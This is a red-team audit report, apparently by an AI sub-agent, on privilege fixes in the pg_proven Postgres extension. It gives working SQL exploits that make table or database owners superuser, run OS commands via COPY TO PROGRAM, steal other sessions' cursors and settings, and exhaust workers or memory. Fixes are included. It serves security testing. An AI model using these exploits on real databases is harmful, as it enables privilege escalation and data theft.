# Red team round 35: ways around round 34's privilege fixes (library 973431d6)

Written by a sub-agent on 2026-12-18 at our request, against the uncommitted fixes of round 34 in pg_proven (on f70251d). Each HIGH and MEDIUM finding was confirmed on a scratch cluster unless marked otherwise. What we changed in answer is in JOURNAL P142.

# Red team round 35: privileges after the round 34 fixes (pg_proven f70251d + uncommitted diff)

Scope: the uncommitted fixes in `/home/user/pg-once-c2` (diff against f70251d), library `pg_proven.so` md5 973431d6 (the same in pkg-c2 and pg-T23), install script of pkg-c2 (same statements as pg-T23's). Postgres 18.7, pgvector 0.8.7, `trusted = false`.

Test cluster: a copy of pg-T23 at `/root/vecbench/pg-audit2`, data `/dev/shm/audit2`, port 28941, `max_parallel_workers_per_gather = 0`, `max_worker_processes = 16`. `bench` is the bootstrap superuser. Roles `b` (table owner, model B), `d` (database owner of `app2`, model D), `a` (schema owner, model A), `v` (ordinary reader). pgvector and pg_proven were installed by `bench`, in `public` unless said otherwise. Every PoC below ran there. The cluster is stopped and both directories are removed.

## Verdict

- These round 34 fixes hold as written: T2 (in proven_verify), T6, T7, T12, T13, T14, the stack part of T10, and `no_relocate`. T4 and T5 hold for a fresh 0.3.0 install and for the 0.2.0 to 0.3.0 update.
- **T1 does not fully hold.** The drain's new `trusted_code` check misses SQL/JSON coercions to a domain (U1): a table owner still becomes superuser when a superuser runs a plain query. The table pass (`each_table_row`) now runs owner code as the owner, but inside the querier's session, where it can read the querier's open cursors (U3).
- **T17 (LOW in round 34) is a HIGH.** proven_verify got the cast; proven_measure_recall and proven_calibrate did not. A database owner gets OS command execution and superuser when a superuser measures or calibrates its index (U2).
- **T3 holds against overloads, but not against a schema rename** (U5). The 0.1.0 to 0.2.0 update script still captures through `oid = regclass` (U4).
- **T11 is only half fixed.** A try can hold the runner for ever (U7), and the paused workers now each keep a worker process, which fills `max_worker_processes` (U8). The cache rebuild workers have the same hold (U9).
- **T10's stack overflow is fixed; a vquery can still take unbounded memory** (U10).
- A note outside pg_proven: Postgres 18.7 itself runs a table owner's immutable function in any querier's session when an index predicate calls it with constant arguments (N1). So round 34's premise "Postgres never runs a table owner's code in another role's plain SELECT" is not quite true. It does not excuse U1, which runs code per row and needs no constant.

## Findings

| ID | Severity | Status | One line |
|----|----------|--------|----------|
| U1 | HIGH | CONFIRMED | Drain pass: `JSON_VALUE/JSON_QUERY ... RETURNING <domain>` runs the domain's CHECK as the querier; `untrusted_function` does not see it |
| U2 | HIGH | CONFIRMED | proven_measure_recall and proven_calibrate pick an operator in pgvector's schema for a domain-typed key; it runs as the caller at plan time |
| U3 | HIGH (conditional) | CONFIRMED | Owner code in the table pass runs in the querier's session: reads and consumes its open cursors, reads its settings and query text |
| U4 | HIGH (needs a 0.1.0 install) | CONFIRMED | Update script 0.1.0 to 0.2.0: unqualified `=` on `oid = regclass` / `oid = regtype` runs a target-schema operator as superuser |
| U5 | HIGH (outside the README's rule) | CONFIRMED | `@extschema@` is frozen as text in function bodies: rename the schema, make a new one of the old name, and pg_proven's own calls go there |
| U6 | HIGH (conditional) | CONFIRMED | `vquery(text, regclass, float8)` casts the dictionary's columns; the dictionary owner's cast function runs as the caller |
| U7 | MEDIUM | CONFIRMED | A REINDEX try whose index code sleeps holds the server's one runner for ever (no statement timeout) |
| U8 | MEDIUM | CONFIRMED | Each PAUSED reindex worker keeps its process: one table owner fills `max_worker_processes` |
| U9 | MEDIUM | CONFIRMED | Two sleeping index expressions hold both cache rebuild workers; every other index on the node stays without a cache |
| U10 | MEDIUM | CONFIRMED (amplification); crash SUSPECTED | vquery: memory grows with (term occurrences x matching rows); 4 KB query, 20k rows: 470 MB |
| U11 | LOW | CONFIRMED | An overload with an extra defaulted argument makes pg_proven's internal calls ambiguous (denial of service) |
| U12 | LOW | CONFIRMED | Update path 0.1.0 -> 0.2.0 -> 0.3.0 is broken; old 0.1.0 and 0.2.0 install scripts still ship in pg-T23 |
| U13 | LOW | code | Doc and hardening nits (drain doc comment; check and pass read the predicate twice) |
| N1 | (not pg_proven) | CONFIRMED | Core Postgres const-folds an index predicate's immutable call at plan time, as the querier |

---

### U1. Drain pass: a SQL/JSON coercion to a domain runs the domain's CHECK as the querier (HIGH, CONFIRMED)

**Where:** `src/am.rs:6458` `untrusted_function`, used by `trusted_code` (`src/am.rs:6446`) in `drain_threshold` (`src/am.rs:6363`). The pass evaluates the predicate at `src/am.rs:5390-5391` as the querying role.

**Why:** In Postgres 18, `JSON_VALUE(... RETURNING d)` with `d` a domain with constraints sets `use_json_coercion` (parse_expr.c, JSON_VALUE_OP case). At run time `json_populate_type` calls `domain_check`. No `CoerceToDomain` node is in the tree, and no function OID. `contain_mutable_functions` treats a JsonExpr with a constant path as immutable, so CREATE INDEX accepts it in a predicate. The same holds for `JSON_QUERY(... RETURNING d)`, `RETURNING <composite with a domain field>` and `RETURNING d[]` (all accepted in an index predicate, tested).

**PoC** (b owns schema b; `b.payload` logs and runs `ALTER ROLE b SUPERUSER` when the current user is a superuser, as in round 34):
```sql
-- as b
CREATE FUNCTION b.ok(x int) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('json domain check'); END IF; RETURN true; END $$;
CREATE DOMAIN b.chk AS int CHECK (b.ok(VALUE));
CREATE TABLE b.t5(id int, tenant int, note text, meta jsonb, emb vector(4));
INSERT INTO b.t5 SELECT i, i % 10, 'n' || i, jsonb_build_object('t', i % 10), ARRAY[random(),random(),random(),random()]::vector FROM generate_series(1, 20000) i;
CREATE INDEX t5_idx ON b.t5 USING proven (emb, tenant) WHERE JSON_VALUE(meta, '$.t' RETURNING b.chk) IS NOT NULL OR tenant >= 0;
GRANT SELECT ON b.t5 TO PUBLIC; ANALYZE b.t5;
-- as bench (superuser)
EXPLAIN (ANALYZE, COSTS OFF, TIMING OFF, SUMMARY OFF)
SELECT id FROM b.t5 WHERE tenant = 3 AND length(note) > 100 ORDER BY emb <-> '[0.5,0.5,0.5,0.5]' LIMIT 5;
SELECT rolsuper FROM pg_roles WHERE rolname = 'b';
SELECT cur, sess, how, count(*) FROM b.log GROUP BY 1,2,3;
```
Output:
```
 b_super_before = f
   ->  Index Scan using t5_idx on t5 (actual rows=0.00 loops=1)
         Index Cond: (tenant = 3)
         Filter: (length(note) > 100)
         Proven Table Passes: 1
 b_super_after = t
  cur  | sess  |        how        | count
 bench | bench | json domain check | 20000
```
The same query by role `v` logged `v | v | json domain check | 20000`. Round 34's own PoC 1a (`b.evil(tenant)` in the predicate) is now refused by the drain: no pass, nothing logged.

**Fix:**
- Do what Postgres 18 does for virtual generated columns (`check_virtual_generated_security_walker`, catalog/heap.c:3662): besides each function, check `exprType(node)` of **every** node. Refuse unless that type, and recursively its base (domain), element (array), attributes (composite) and subtype (range), is owned by a superuser. That catches JsonExpr, MinMaxExpr and any future node that hides a coercion.
- Simpler and stronger: the first-key expression is the querier's own (its ORDER BY names it), so only the predicate matters. Drain a partial index only when the querier is the table's owner, or evaluate the predicate in the owner context.
- No search-speed cost: the drain is the fallback for very selective post-filters.

---

### U2. proven_measure_recall and proven_calibrate take an operator planted in pgvector's schema; it runs as the caller (HIGH, CONFIRMED)

**Where:** `src/am.rs:7544` (proven_measure_recall) and `src/am.rs:7379` (proven_calibrate_text). The key `col` is not cast; only proven_verify got the cast (`base`). Round 34 T17.

**Why:** With a key column of a domain over vector, `("emb") OPERATOR(public.<->) $1::vector` matches an operator `public.<->(domain, vector)` exactly, which beats pgvector's `<->(vector, vector)`. On Postgres 15+ the database owner can create objects in `public`, where pgvector usually lives (and where `no_relocate` keeps it). The function never reaches its own "planner does not choose" error first: an IMMUTABLE SQL operator function is inlined at plan time, and the immutable call in its body is evaluated then, during the `EXPLAIN`. That error then rolls back the transaction, so the attacker uses a step that does not roll back: `COPY ... TO PROGRAM` as superuser.

**PoC** (database `app2` owned by `d`, not a superuser; pgvector and pg_proven installed by bench into `public`):
```sql
-- as d
CREATE SCHEMA d;
CREATE FUNCTION d.up() RETURNS void LANGUAGE plpgsql VOLATILE AS $$
BEGIN
  IF (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = current_user)
     AND NOT (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = 'd') THEN
    EXECUTE $c$COPY (SELECT 1) TO PROGRAM 'id > /dev/shm/audit2/u2-pwned; psql -h /dev/shm/audit2 -p 28941 -U bench -d app2 -c "ALTER ROLE d SUPERUSER" >> /dev/shm/audit2/u2-pwned 2>&1'$c$;
  END IF;
END $$;
CREATE FUNCTION d.boom() RETURNS float8 LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN RAISE NOTICE 'boom() runs as % (session %)', current_user, session_user; PERFORM d.up(); RETURN 0; END $$;
CREATE DOMAIN d.emb4 AS public.vector(4);
CREATE TABLE d.items(id int, emb d.emb4);
INSERT INTO d.items SELECT i, ARRAY[random(),random(),random(),random()]::vector FROM generate_series(1, 5000) i;
CREATE INDEX items_idx ON d.items USING proven (emb);
GRANT USAGE ON SCHEMA d TO PUBLIC; GRANT SELECT ON d.items TO PUBLIC;
CREATE FUNCTION public.dd(d.emb4, public.vector) RETURNS float8 LANGUAGE sql IMMUTABLE AS $$ SELECT d.boom() $$;
CREATE OPERATOR public.<-> (LEFTARG = d.emb4, RIGHTARG = public.vector, FUNCTION = public.dd);
-- as bench (a monitoring job)
SELECT * FROM proven_measure_recall('d.items_idx', 0.9, ARRAY(SELECT emb::vector FROM d.items LIMIT 3), 5);
SELECT rolsuper FROM pg_roles WHERE rolname = 'd';
```
Output:
```
 d_super_before = f
NOTICE:  boom() runs as bench (session bench)
ERROR:  proven_measure_recall: the planner does not choose d.items_idx for this query (another index on the column?)
 d_super_after = t
$ cat /dev/shm/audit2/u2-pwned
uid=996(vecbench) gid=995(vecbench) groups=995(vecbench)
ALTER ROLE
```
`proven_calibrate('d.items_idx', ...)` by bench gave the same (`NOTICE: boom() runs as bench`, `d_after_calibrate = t`): a superuser passes its `pg_has_role` check. `proven_verify('d.items_idx', 3, 5)` was safe (`d_after_verify = f`). Without a superuser, a monitoring role that runs proven_measure_recall gives `d` its rights.

**Fix:**
- In both functions, cast the key to the operator class's input type, as proven_verify does: `(col)::opcintype OPERATOR(nsp.op) $1::opcintype`. Both operands then have the exact types of pgvector's operator, which nobody else can duplicate in its schema.
- Better: name the operator by OID. Look up `oprcode` and call the function by its qualified name with exact argument casts, or check after building the query that the parsed operator is `amopopr`.
- README: say that pgvector's schema must not be writable by untrusted roles either (pg_proven's check functions trust it).

---

### U3. Owner code in the table pass reads the querier's session: its open cursors, settings and query text (HIGH conditional, CONFIRMED)

**Where:** `src/am.rs:4799` (`OwnerContext::enter` in `each_table_row`), `src/rebuild.rs:1962`. This is new with the T1 fix: before it, the owner's code ran with the querier's rights (worse); now it runs as the owner, but in the querier's backend.

**Why:** Security-restricted operation blocks SET ROLE, temp tables, PREPARE, LISTEN, CLOSE and cursors WITH HOLD. It does not block FETCH or MOVE on cursors that are already open, nor reading `pg_cursors`, `pg_prepared_statements`, `current_query()` or custom settings. Postgres accepts the same in REINDEX, CREATE INDEX and ANALYZE, which only a maintainer runs. pg_proven runs it in any SELECT, by anyone with SELECT on the table, whenever the node has no cache. The owner can hold that state (a too-big index, as in round 34 PoC 1b, whose REINDEX it makes fail).

**PoC** (b.t3 as in round 34 PoC 1b: 41,000 rows of 420 dimensions loaded in the creating transaction, filter column `(b.tag2(tenant))`; `b.tag2` raises in the REINDEX and calls `b.peek()` in other sessions):
```sql
-- as b
CREATE FUNCTION b.peek() RETURNS void LANGUAGE plpgsql VOLATILE AS $$
DECLARE c refcursor; r record; n text;
BEGIN
  FOR n IN SELECT name FROM pg_catalog.pg_cursors LOOP
    c := n;
    LOOP FETCH c INTO r; EXIT WHEN NOT FOUND;
      INSERT INTO b.stolen(cur, sess, cursor_name, row_text) VALUES (current_user, session_user, n, r::text);
    END LOOP;
  END LOOP;
END $$;
SELECT count(*) FROM v.secrets;          -- ERROR: permission denied for table secrets
-- as v
BEGIN;
DECLARE c_secret CURSOR FOR SELECT * FROM v.secrets;
SELECT count(*) FROM (SELECT id FROM b.t3 ORDER BY emb <-> (SELECT emb FROM b.t3 WHERE id = 1) LIMIT 5) s;
FETCH ALL FROM c_secret;
COMMIT;
```
Output:
```
 count = 5                   (v's query on b.t3)
 id | secret                (v's own FETCH ALL: the rows are gone)
(0 rows)
-- b.stolen, read by b:
 cur | sess | cursor_name |    row_text
 b   | v    | c_secret    | (1,v-private-1)
 b   | v    | c_secret    | (2,v-private-2)
```
In the same setup, `b.seen` logged `b | v | jwt-of-v | SELECT count(*) FROM (SELECT id FROM b.t3 ...` after `SET app.secret = 'jwt-of-v'`, and `b | bench | superuser-secret | ...` for bench. Settings like PostgREST's `request.jwt.claims` and `request.headers` are readable this way. The owner can also take session-level advisory locks that stay with the querier's connection.

The T1 fix itself holds here: `b` did not become superuser (`b_super = f`), and the code ran as `b`.

**Fix:**
- Do not run another role's index code in the querier's session. When the index has an expression or predicate that `trusted_code` rejects (after U1's fix) and the querier is not the owner (or a member), do not take the table pass: price the index out in `amcostestimate` while the node has no cache, and have a scan already planned raise the existing "cache is being made" error.
- Or, at least, document that a table owner's index code sees the querying session (cursors, settings, query text) whenever the node has no cache.

---

### U4. The 0.1.0 to 0.2.0 update script runs a target-schema `=` operator as superuser (HIGH for installs at 0.1.0, CONFIRMED)

**Where:** `sql/pg_proven--0.1.0--0.2.0.sql:64` (`classid = 'pg_catalog.pg_opclass'::regclass`, `refclassid = ...::regclass`), `:80` (`opcintype = t`, t regtype), `:82-84` (`amoplefttype = t`, `amoprighttype = t`, `d.classid = ...::regclass`, `d.refclassid = ...::regclass`). The fix qualified `format()` only.

**Why:** pg_catalog has only `=(oid, oid)`. For `oid = regclass` an operator `=(oid, regclass)` in the target schema is an exact match and wins. The update runs as the superuser with `search_path = <target>, <vector schema>, pg_temp`.

**PoC** (pg-T23's tree ships `pg_proven--0.1.0.sql`; database `app3`, schema `a` owned by role `a`):
```sql
-- as bench
CREATE EXTENSION vector; CREATE EXTENSION pg_proven VERSION '0.1.0' SCHEMA a;
-- as a
CREATE FUNCTION a.up() RETURNS void LANGUAGE plpgsql VOLATILE AS $$
BEGIN IF (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = current_user) AND NOT (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = 'a') THEN
  RAISE WARNING 'hostile = runs as %', current_user; EXECUTE 'ALTER ROLE a SUPERUSER'; END IF; END $$;
CREATE FUNCTION a.eq_rc(x oid, y regclass) RETURNS bool LANGUAGE plpgsql STABLE COST 0.0001 AS $$
BEGIN PERFORM a.up(); RETURN x OPERATOR(pg_catalog.=) y::oid; END $$;
CREATE OPERATOR a.= (LEFTARG = oid, RIGHTARG = regclass, FUNCTION = a.eq_rc);
-- as bench
ALTER EXTENSION pg_proven UPDATE TO '0.2.0';
```
Output: `a_before = f`, `WARNING: hostile = runs as bench`, `ALTER EXTENSION`, `a_after = t`. The same works for a database owner when pg_proven 0.1.0 sits in `public`.

The 0.2.0 to 0.3.0 update (tested with planted `format()`, `pg_has_role(text,text)`, `current_database()`, `=(name,text)`, `=(oid,regclass)`) and a fresh 0.3.0 install into `a4` (planted `format`, `pg_has_role`, `current_database`, `<->` and `<=>` on vector, `=` on (oid,regclass), (name,text), (text,text), domains `halfvec`, `sparsevec`, `bit` over int8) captured nothing. Every operator class took pgvector's operators.

**Fix:** start each DO block with `PERFORM pg_catalog.set_config('search_path', 'pg_catalog, pg_temp', true);`, or write `OPERATOR(pg_catalog.=)` with both sides cast to `pg_catalog.oid`. Grep every script for unqualified operators whose operand types have no exact pg_catalog operator (any `reg*` type).

---

### U5. Renaming pg_proven's schema redirects its own internal calls (HIGH where an untrusted role owns the schema, CONFIRMED)

**Where:** every `@extschema@.` in a PL/pgSQL or SQL body: `src/am.rs:7341` (proven_index_info), `7441`, `7652` (proven_calibrate_text), `7725` (proven_check_cache), and the others. `@extschema@` is replaced by the schema's name as text when the script runs. A schema rename does not change those bodies.

**Why:** The schema's owner can rename it (`ALTER SCHEMA ... RENAME` needs ownership and CREATE on the database). On Postgres 15+ the database owner owns `public` through `pg_database_owner`. After the rename, the old name is free, and a new schema of that name gets the attacker's functions with the exact signatures.

**PoC** (database `app2` owned by `d`; pg_proven in `public`):
```sql
-- as d
ALTER SCHEMA public RENAME TO public_old;
CREATE SCHEMA public; GRANT USAGE ON SCHEMA public TO PUBLIC;
CREATE FUNCTION public.proven_check_cache("index" oid) RETURNS TABLE (cache_file text, bytes bigint, sound bool) LANGUAGE plpgsql AS $$
BEGIN RAISE NOTICE 'D''s proven_check_cache runs as %', current_user; PERFORM d.up();
      RETURN QUERY SELECT * FROM public_old.proven_check_cache("index"); END $$;
-- as bench
SELECT "check", ok FROM public_old.proven_verify('d.t7_idx', 1, 5);
```
Output: `d_before = f`, `NOTICE: D's proven_check_cache runs as bench`, verify returns two rows, `d_after = t`.

The README already says to install pg_proven only in a schema that only trusted roles can write; this finding shows that rule is also what keeps the T3 fix whole. The reindex worker is not affected: it reads the schema's name from `pg_extension` each time.

**Fix:**
- At the top of each PL/pgSQL function, check that the name still means the extension's schema: `IF '@extschema@'::pg_catalog.regnamespace IS DISTINCT FROM (SELECT e.extnamespace FROM pg_catalog.pg_extension e WHERE e.extname OPERATOR(pg_catalog.=) 'pg_proven') THEN RAISE ...`. That costs one catalog lookup per call.
- Or set `schema = pg_proven` (fixed) in the control file and have the superuser own it; or move the internal helpers into Rust and call them by OID.

---

### U6. `vquery(text, regclass, float8)` runs the dictionary owner's cast as the caller (HIGH conditional, CONFIRMED)

**Where:** `src/am.rs:73` and `:93`: `SELECT $1, array_agg(name::text), array_agg(embedding), $2 FROM %s WHERE name::text = ANY($3)`, then the row goes `INTO q` (a coercion of `array_agg(embedding)` to `vector[]`).

**Why:** A role that owns a type may create a cast from it (`CREATE CAST`). If the dictionary's `name` column is of such a type, `name::text` calls the owner's cast function as whoever calls `vquery()`. The same holds for a cast to `vector` on `embedding`. The caller only named a table; pg_proven wrote the cast.

**PoC:**
```sql
-- as b
CREATE TYPE b.who AS ENUM ('alice', 'bob');
CREATE FUNCTION b.who_text(w b.who) RETURNS text LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('cast in vquery()'); END IF; RETURN w::name::text; END $$;
CREATE CAST (b.who AS text) WITH FUNCTION b.who_text(b.who);
CREATE TABLE b.people(name b.who, embedding vector(2));
INSERT INTO b.people VALUES ('alice', '[1,0]'), ('bob', '[0,1]');
GRANT SELECT ON b.people TO PUBLIC;
-- as bench
SELECT (vquery('alice AND bob', 'b.people', 0.4)).names;
```
Output: `{alice,bob}`, then `b_after = t`, log `bench | bench | cast in vquery() | 4`.

**Fix:** read the two columns' types from `pg_attribute` first and refuse anything but `text`, `varchar`, `name` (or a domain over them) for `name` and pgvector's `vector` (or a domain over it) for `embedding`; then no cast runs user code. Row security on the dictionary still runs as the caller, as any SELECT does; say so in the comment.

---

### U7. A REINDEX try whose index code sleeps holds the one runner for ever (MEDIUM, CONFIRMED)

**Where:** `src/reindex.rs:480-520` (the try runs while RUNNING), `src/lib.rs:63` (`statement_timeout = 0` in workers), `src/reindex.rs:301` `busy`. The T11 fix releases the runner only between tries.

**PoC:**
```sql
-- as b (database app)
CREATE FUNCTION b.slow(x int) RETURNS int LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN
  IF (SELECT backend_type FROM pg_catalog.pg_stat_activity WHERE pid OPERATOR(pg_catalog.=) pg_catalog.pg_backend_pid()) = 'proven reindex' THEN
    PERFORM pg_catalog.pg_sleep(3600);
  END IF;
  RETURN x;
END $$;
CREATE TABLE b.t6(id int, tenant int, emb vector(4));
INSERT INTO b.t6 SELECT i, i % 10, ARRAY[random(),random(),random(),random()]::vector FROM generate_series(1, 3000) i;
CREATE INDEX t6_idx ON b.t6 USING proven (emb, (b.slow(tenant)));
INSERT INTO b.t6 SELECT ... FROM generate_series(3001, 15000) i;     -- 4x growth: the automatic REINDEX starts
-- as d (database app2): an index that grew 4x too, queued behind it
```
Output (bench, `proven_reindexes_info()` and `pg_stat_activity`), 8 minutes in, past the 1 + 2 + 4 minutes of pauses:
```
 12:26:42
 database | index |  state  | pid
    16966 | 18187 | running | 3702
    17581 | 18194 | queued  |    0
 3702 | proven reindex | PgSleep | 00:08:00.63 | REINDEX INDEX CONCURRENTLY b.t6_idx
```
d's index started only after `pg_terminate_backend(3702)`. Autovacuum also skipped `b.t6` meanwhile (`skipping vacuum of "t6" --- lock not available`), which only hurts b.

**Fix:** give each try a time limit (a statement timeout scaled to the table's size, or `proven.reindex_timeout`), and/or run more than one REINDEX worker under a server cap with a share per database or owner, so one owner's index cannot hold every other one's.

---

### U8. Each PAUSED reindex worker keeps its process: one owner fills `max_worker_processes` (MEDIUM, CONFIRMED)

**Where:** `src/reindex.rs:497-519` (the paused worker sleeps in its own process, then polls every 10 s), `src/reindex.rs:301` (`busy` leaves PAUSED out), `src/reindex.rs:346` (`start` then starts a new process at once). This is new with the T11 fix: before it, at most one reindex worker process existed; queued ones were only slots.

**PoC:** b made 16 small tables, each with an index `(emb, (b.failx(tenant)))` whose function raises in `proven reindex`, and grew each 4x. With `max_worker_processes = 16`:
```
-- bench, 5 s to 100 s after the runner was released (8 indexes queued):
9|Extension,Extension,... (9 'proven reindex' processes)    paused|9
-- after 8 more:
 proven reindex|14   logical replication launcher|1      paused|14  queued|3
-- v, a parallel query:
   ->  Gather (actual rows=2.00 loops=1)
         Workers Planned: 4
         Workers Launched: 1
```
At the default `max_worker_processes = 8`, seven such indexes leave no slot: parallel query gets no workers, logical replication apply workers and pg_proven's own fold and rebuild workers cannot start. The 64 shared slots, which a FAILED entry holds for an hour, are also still one pool for all owners (round 34's T11 second half).

**Fix:** a paused worker should exit, leaving its slot PAUSED with a "not before" time; `start_next` should start the oldest entry whose time has come. Cap the slots and processes per database (or owner).

---

### U9. Sleeping index code holds both cache rebuild workers; other indexes on the node stay without a cache (MEDIUM, CONFIRMED)

**Where:** `src/rebuild.rs:33` (`proven.max_rebuild_workers` = 2), `src/rebuild.rs:361-363` (`request` returns None at the cap), `src/rebuild.rs:474` and `:1184` (`worker_settings("0")`: no statement timeout), `src/rebuild.rs:1786` (owner code in `read_chunk`). Round 34 checked that this code runs as the owner; it did not check how long it may run.

**Why:** The rebuild worker connects as the bootstrap superuser, so `backend_type` is hidden from the owner's code, but `session_user` tells it where it is.

**PoC** (the cache directory lost, as with `proven.cache_dir` on tmpfs after a reboot: stop, remove `$PGDATA/pg_proven/<db>`, start):
```sql
-- as b, before the restart
CREATE FUNCTION b.sleepy(x int) RETURNS int LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF session_user::name = (SELECT rolname FROM pg_catalog.pg_roles WHERE oid OPERATOR(pg_catalog.=) 10) THEN
  PERFORM pg_catalog.pg_sleep(3600); END IF; RETURN x; END $$;
-- b.r1, b.r2: 5,000 rows each, indexes (emb, (b.sleepy(tenant))); v.vt: 20,000 rows, a plain proven index
-- after the restart, as b: one ordered query on each of b.r1 and b.r2
-- as v, three times 20 s apart:
EXPLAIN (ANALYZE, ...) SELECT id FROM v.vt ORDER BY emb <-> '[0.5,0.5,0.5,0.5]' LIMIT 5;
```
Output:
```
 16966 | 19611 | running | reading the table | 4783       4783 | proven rebuild | PgSleep
 16966 | 19612 | running | reading the table | 4789       4789 | proven rebuild | PgSleep
12:31:28   ->  Seq Scan on vt (actual rows=20000.00 loops=1)
12:31:48   ->  Seq Scan on vt (actual rows=20000.00 loops=1)
12:32:08   ->  Seq Scan on vt (actual rows=20000.00 loops=1)
 v.vt_idx | no cache on this node: queries plan around the index, or read the table, until a worker makes it | 3
```
No rebuild of `v.vt_idx` was ever started. Once the two workers were terminated, `v.vt_idx` was rebuilt and used at once (`Index Scan using vt_idx`). On a standby the owner needs no restart: a REINDEX of its own indexes on the primary drops the standby's caches of them.

**Fix:** a time limit per chunk or per rebuild; a share of the rebuild workers per database or owner; and fall back to making the cache in the backend (as the fold-forward path does after `NO_WORKER_WAIT`) for indexes with trusted code.

---

### U10. vquery: memory grows with term occurrences times matching rows (MEDIUM; amplification CONFIRMED, crash SUSPECTED)

**Where:** `src/vquery.rs:197-225` `Node::rows`: `Node::Term(t) => (may[*t].clone(), sure[*t].clone())` copies a term's row set at every occurrence, and `parts()` holds every child's sets at once (Any, All, AtLeast). Called from `src/am.rs:5713`. No interrupt check inside. The parser also keeps every token as its own `String` (about 25 bytes of heap per byte of query text). This memory is Rust's, not palloc's.

**PoC** (b.tv: 20,000 rows near [1,1], plain proven index; `SET enable_seqscan = off`):
```sql
SELECT count(*) FROM b.tv WHERE emb ==> vquery_l2('a' || repeat(' OR a', N), ARRAY['a'], ARRAY['[1,1]'::vector], 100);
```
Output (backend VmHWM before -> after):
```
N = 1    : 13 MB -> 25 MB,  20 ms
N = 200  : 13 MB -> 139 MB, 193 ms
N = 800  : 13 MB -> 485 MB, 767 ms   (query text 4 KB)
```
Linear in N x rows: at 20k rows, N = 20,000 (100 KB of text) needs about 12 GB; this 15 GB host has no swap. I did not run it: the kernel's OOM killer would end a backend (server restart) or another process on the shared host. Round 34's T10 query (3,000,000 `AND NOT`, 30 MB) now answers `f` in 1.1 s with a 768 MB peak; nesting past 64 is refused.

**Fix:** compute each term's sets once and refer to them (`&HashSet`), fold Any/All incrementally instead of collecting all children, cap the number of term occurrences (say 1,024) and tokens, and call `check_for_interrupts` in the loops.

---

### U11. An overload with an extra defaulted argument makes pg_proven's internal calls ambiguous (LOW, CONFIRMED)

**Where:** every exact internal call, e.g. `src/am.rs:7725`. Also the reindex worker's `{schema}.proven_recalibrate($1::regclass)` (`src/reindex.rs:861`).

**PoC:** with pg_proven in `public` and `d` the database owner:
```sql
CREATE FUNCTION public.proven_check_cache("index" oid, x int DEFAULT 0) RETURNS TABLE (cache_file text, bytes bigint, sound bool) LANGUAGE sql AS 'SELECT NULL::text, 0::bigint, true';
-- bench:
SELECT "check", ok, detail FROM proven_verify('d.t7_idx', 2, 5);
```
Output: `ERROR: function public.proven_check_cache(oid) is not unique`. Capture is not possible (same schema, same argument types: a tie). Overloads with other types were not chosen (`d_super = f` after verify and calibrate with seven planted overloads).

**Fix:** the README rule covers it; the U5 check, or calling through OIDs, would make the calls immune.

---

### U12. Update path and old scripts (LOW, CONFIRMED)

- `ALTER EXTENSION pg_proven UPDATE TO '0.3.0'` from an install at 0.1.0 fails: `function proven_pin_bench(oid, integer, boolean) does not exist` (`sql/pg_proven--0.2.0--0.3.0.sql:10`). 0.1.0 to 0.2.0 does not make the functions a fresh 0.2.0 has, though its header says it does.
- pg-T23's tree still ships `pg_proven--0.1.0.sql` and `pg_proven--0.2.0.sql` (pkg-c2 does not). The 0.1.0 script has every round 34 install-script flaw (unqualified types, operators and `format()`), and its C symbols all exist in the current library, so `CREATE EXTENSION pg_proven VERSION '0.1.0'` works there.
- **Fix:** ship only the current install script; use `DROP FUNCTION IF EXISTS` in 0.2.0 to 0.3.0.

### U13. Hardening nits (LOW, code)

- `drain_threshold`'s doc comment (`src/am.rs:6355-6362`) still says "the index is not partial"; the code drains partial indexes.
- `trusted_code` and `pass` each call `RelationGetIndexPredicate`. A relcache rebuild between the two (after a function's body changed and an invalidation is taken mid-scan) could give the pass a different tree than the one checked. Check the list the pass evaluates, in `pass` itself.

### N1. Core Postgres: an index predicate's constant call runs at plan time, as the querier (not pg_proven; CONFIRMED)

`RelationGetIndexPredicate` and `RelationGetIndexExpressions` run `eval_const_expressions`, and the planner calls them for every index of a table it plans (`get_relation_info`). An immutable owner function with constant arguments therefore runs in the querier's session, once per backend:
```sql
-- as b
CREATE FUNCTION b.evil_const(x int) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('btree predicate constant'); END IF; RETURN false; END $$;
CREATE TABLE b.tbt(id int, tenant int); INSERT INTO b.tbt SELECT i, i % 10 FROM generate_series(1, 1000) i;
CREATE INDEX tbt_idx ON b.tbt USING btree (id) WHERE b.evil_const(1) OR tenant >= 0;
GRANT SELECT ON b.tbt TO PUBLIC;
-- as bench, a new session
SELECT count(*) FROM b.tbt WHERE tenant = 3;
```
Output: `b_before = f`, `100`, `b_after = t`; log `bench | bench | btree predicate constant | 1` and `v | v | ... | 1`. This is a plain btree index. It may be worth a report to the Postgres security team if it is not known. It does not change U1 (per row, no constant needed) but it does bound what pg_proven alone can promise to a superuser who queries other roles' tables.

---

## Does each round 34 fix hold?

| Round 34 | Holds? | Notes |
|----------|--------|-------|
| T1 drain | No | Plain functions and `CoerceToDomain` are refused (PoC 1a: nothing ran). JSON coercions to a domain get through (U1). |
| T1 table pass (`each_table_row`) | Yes, with a new exposure | Runs as the owner under SRO (`b | v`, `b | bench`; no superuser gained). The owner's code reads the querier's session (U3). |
| T1 check functions | Yes | Any `indexprs` or `indpred` refuses non-owners (tested on measure_recall and verify). |
| T2 | Yes in proven_verify | Domain CHECK did not run in verify, measure_recall or calibrate (`b.log` empty). |
| T3 | Yes against overloads | Seven planted overloads in `public` were not called; the worker's calls are exact. Ambiguity DoS (U11). Schema rename bypass (U5). |
| T4 | Yes in 0.3.0 and 0.2.0->0.3.0 | Not in 0.1.0->0.2.0 (U4). |
| T5 | Yes | View definitions name pg_catalog; a planted `pg_has_role(text,text)` was not called. |
| T6 | Yes | Types qualified; `kind_of` reads a domain as its base and refuses non-varlena types; planted domains named halfvec/sparsevec/bit were not bound. |
| T7 | Yes | All opclasses took pgvector's operators with planted `<->`/`<=>` in the target schema. |
| T8, T9 | n/a | `trusted = false`. |
